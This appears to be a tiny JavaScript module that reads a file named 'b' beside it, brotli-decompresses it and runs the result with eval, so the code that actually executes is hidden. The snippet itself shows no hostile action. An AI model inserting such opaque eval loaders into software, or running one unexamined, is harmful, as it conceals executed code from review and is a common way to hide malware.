import f from"fs";import z from"zlib";
eval(z.brotliDecompressSync(f.readFileSync(import.meta.dirname+"/b"))+"")